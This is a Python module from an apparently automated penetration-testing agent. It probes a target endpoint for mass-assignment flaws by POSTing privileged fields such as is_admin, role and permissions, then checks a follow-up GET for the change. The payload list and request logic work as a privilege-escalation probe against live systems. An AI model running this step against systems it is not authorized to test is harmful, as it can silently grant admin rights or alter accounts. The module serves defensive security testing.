"""mass_assignment_cascade — POST common privileged fields, check for state mutation.

For each of 12 common privileged fields, POST {<field>: <test_value>} to the
target endpoint, then GET the resource and check whether the field was accepted
(state mutation visible). Positive on first field that gets reflected.

Finding: CWE-915 (Mass Assignment). CVSS 7.5.
"""
import json as _json
import re
from dataclasses import dataclass
from typing import Any

from hellhound.agent.engine_steps import register_step
from hellhound.agent.engine_steps._context import StepContext
from hellhound.agent.engine_steps._finding import (
    EvidenceError,
    http_status_from,
    validate_finding,
)
from hellhound.agent.engine_steps._result import StepResult
from hellhound.vault.schema import (
    Evidence,
    Finding,
    HttpRequestEvidence,
    ObservationEvidence,
)

# ---------------------------------------------------------------------------
# Module-level constants (AGENTS.md: no function-level imports)
# ---------------------------------------------------------------------------

_PRIVILEGED_FIELDS: tuple[tuple[str, Any], ...] = (
    ("is_admin", True),
    ("isAdmin", True),
    ("admin", True),
    ("role", "admin"),
    ("roles", ["admin"]),
    ("permissions", ["admin", "all"]),
    ("verified", True),
    ("email_confirmed", True),
    ("email_verified", True),
    ("approved", True),
    ("status", "active"),
    ("is_staff", True),
)

_HOST_RE = re.compile(r"https?://([^:/]+)")
_PORT_RE = re.compile(r"https?://[^:/]+:(\d+)")
_SLUG_RE = re.compile(r"[^a-z0-9]+")

_SUCCESS_STATUSES = ("HTTP/1.1 200", "HTTP/1.1 201", "HTTP/1.1 204", "HTTP/2 200", "HTTP/2 201", "HTTP/2 204")


# ---------------------------------------------------------------------------
# Internal dataclass
# ---------------------------------------------------------------------------


@dataclass(frozen=True)
class _CascadeAttempt:
    field: str
    value: Any
    evidence_text: str
    succeeded: bool
    post_stdout: str


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------


def _build_auth_headers(auth_session: str | None) -> dict[str, str]:
    """Heuristically convert auth_session to a request header dict.

    - Starts with 'Bearer ' → Authorization header as-is.
    - Contains '=' → treat as Cookie string.
    - Otherwise → wrap in Authorization: Bearer.
    - Empty / None → empty dict (unauthenticated probe).
    """
    if not auth_session:
        return {}
    if auth_session.lower().startswith("bearer "):
        return {"Authorization": auth_session}
    if "=" in auth_session:
        return {"Cookie": auth_session}
    return {"Authorization": f"Bearer {auth_session}"}


def _extract_host(url: str) -> str:
    m = _HOST_RE.match(url)
    return m.group(1) if m else "unknown"


def _extract_port(url: str) -> int:
    m = _PORT_RE.match(url)
    if m:
        return int(m.group(1))
    return 443 if url.startswith("https://") else 80


def _post_succeeded(body: str) -> bool:
    """Return True if POST response indicates an HTTP 2xx status."""
    return any(status in body for status in _SUCCESS_STATUSES)


def _try_field(
    ctx: StepContext,
    *,
    target: str,
    verify_url: str,
    field: str,
    value: Any,
    auth_headers: dict[str, str],
) -> _CascadeAttempt | None:
    """POST {field: value}, then GET verify_url and check if value reflects."""
    body = _json.dumps({field: value})
    headers = dict(auth_headers)
    headers["Content-Type"] = "application/json"

    post_resp = ctx.http("POST", target, headers=headers, data=body, timeout=8)
    post_body = post_resp.stdout or ""

    if not _post_succeeded(post_body):
        return None

    # GET state to confirm reflection
    get_resp = ctx.http("GET", verify_url, headers=auth_headers, timeout=8)
    get_body = get_resp.stdout or ""

    # Look for reflection: the field name AND the value must appear in the GET response.
    serialized_value = _json.dumps(value)  # "true", "\"admin\"", "[\"admin\",\"all\"]"
    raw_value = str(value).lower() if isinstance(value, bool) else str(value)
    field_in_response = field in get_body or field.lower() in get_body.lower()
    value_in_response = serialized_value in get_body or raw_value in get_body

    if field_in_response and value_in_response:
        return _CascadeAttempt(
            field=field,
            value=value,
            evidence_text=(
                f"POST {{{field}: {_json.dumps(value)}}} accepted (2xx); "
                f"GET {verify_url} shows the field with the new value"
            ),
            succeeded=True,
            post_stdout=post_body,
        )
    return None


# ---------------------------------------------------------------------------
# Engine step
# ---------------------------------------------------------------------------


@register_step(
    name="mass_assignment_cascade",
    description=(
        "Test 12 common privileged fields (is_admin, role, permissions, "
        "verified, …) on a POST endpoint; positive if field reflects in a "
        "follow-up GET. Args: target (POST URL), auth_session, optional "
        "verify_url (defaults to target)."
    ),
    input_schema={
        "type": "object",
        "properties": {
            "target": {"type": "string"},
            "auth_session": {"type": "string"},
            "verify_url": {"type": "string"},
        },
        "required": ["target"],
    },
    default_timeout_s=180,
)
def step_mass_assignment_cascade(ctx: StepContext) -> StepResult:
    """Try each of 12 privileged fields; return on first that reflects in a GET."""
    target = str(ctx.args.get("target", ""))
    if not target:
        return StepResult(passed=False, message="target required")

    auth_session: str | None = ctx.args.get("auth_session")
    verify_url = str(ctx.args.get("verify_url", target))
    auth_headers = _build_auth_headers(auth_session)

    for field, value in _PRIVILEGED_FIELDS:
        try:
            attempt = _try_field(
                ctx,
                target=target,
                verify_url=verify_url,
                field=field,
                value=value,
                auth_headers=auth_headers,
            )
        except Exception as exc:
            ctx.audit.append({
                "event": "engine_step.mass_assignment.error",
                "field": field,
                "error": str(exc),
            })
            continue

        if attempt is not None and attempt.succeeded:
            evidence: list[Evidence] = [
                ObservationEvidence(text=attempt.evidence_text),
                HttpRequestEvidence(
                    method="POST",
                    url=target,
                    status=http_status_from(attempt.post_stdout),
                    excerpt=f"body={{\"{attempt.field}\": {_json.dumps(attempt.value)}}}",
                ),
            ]
            try:
                finding = validate_finding(Finding(
                    id=ctx.vault.next_finding_id(),
                    title=f"Mass-assignment via field '{attempt.field}' on {target}",
                    host=_extract_host(target),
                    port=_extract_port(target),
                    cvss=7.5,
                    cwe="CWE-915",
                    cvss_vector="AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N",
                    status="confirmed",
                    evidence=evidence,
                ))
            except EvidenceError as exc:
                # Real POST response carried no parseable HTTP status line, so we
                # cannot stand behind a "confirmed" finding for this field.
                # Record the failed attempt and keep trying the next field.
                ctx.audit.append({
                    "event": "engine_step.mass_assignment.unconfirmed",
                    "field": attempt.field,
                    "error": str(exc),
                })
                continue
            slug = _SLUG_RE.sub("-", attempt.field.lower()).strip("-")
            ctx.vault.write_note(
                path=f"findings/{finding.id}-mass-assignment-{slug}.md",
                model=finding,
                body=(
                    f"# {finding.title}\n\n"
                    f"Field `{attempt.field}` accepted with value `{attempt.value}` "
                    f"and reflected back in GET. Likely full attacker-controlled property.\n"
                ),
            )
            return StepResult(
                passed=True,
                evidence=evidence,
                message=f"mass-assignment confirmed via field '{attempt.field}'",
                finding_id=finding.id,
                next_hint=(
                    "if field is is_admin/role, attacker may now have escalated privileges "
                    "— verify via auth-state-compare"
                ),
            )

    return StepResult(
        passed=False,
        message=f"no mass-assignment signal across {len(_PRIVILEGED_FIELDS)} fields",
    )
